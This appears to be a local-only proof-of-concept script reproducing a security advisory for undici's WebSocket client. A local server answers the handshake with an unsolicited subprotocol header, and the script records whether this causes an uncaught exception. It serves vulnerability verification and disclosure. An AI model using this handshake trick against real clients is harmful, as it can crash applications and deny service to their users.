// Local-only controlled reproduction of GHSA-rfgv-xxqx-mfg5.
// UpstreamWebSocket call shape matches billion-context src/responses-ws.ts:203.
// This probes official undici@7.29.0, whose 112 inlined source files exactly
// matched billion-context@0.1.194 dist/index.js.map (see bundle-version-compare.json).
const http=require('http'),crypto=require('crypto');
const {WebSocket}=require('./undici/package');
let thrown=[];
process.on('uncaughtException',e=>{thrown.push(e.name+': '+e.message);console.log('UNCAUGHT_WITH_BILI_STYLE_HANDLER',e.name,e.message)});
const sockets=[];const server=http.createServer();
server.on('upgrade',(req,sock)=>{sockets.push(sock);const accept=crypto.createHash('sha1').update(req.headers['sec-websocket-key']+'258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64');sock.write('HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: '+accept+'\r\nSec-WebSocket-Protocol: unsolicited\r\n\r\n');});
server.listen(0,'127.0.0.1',()=>{const url='ws://127.0.0.1:'+server.address().port+'/responses';const ws=new WebSocket(url,{headers:{}});ws.addEventListener('open',()=>console.log('OPEN'));ws.addEventListener('error',()=>console.log('PUBLIC_ERROR_EVENT'));ws.addEventListener('close',()=>console.log('PUBLIC_CLOSE_EVENT'));setTimeout(()=>{for(const s of sockets)s.destroy();server.close();console.log(JSON.stringify({version:'7.29.0',uncaught:thrown,node:process.version}));},1200);});
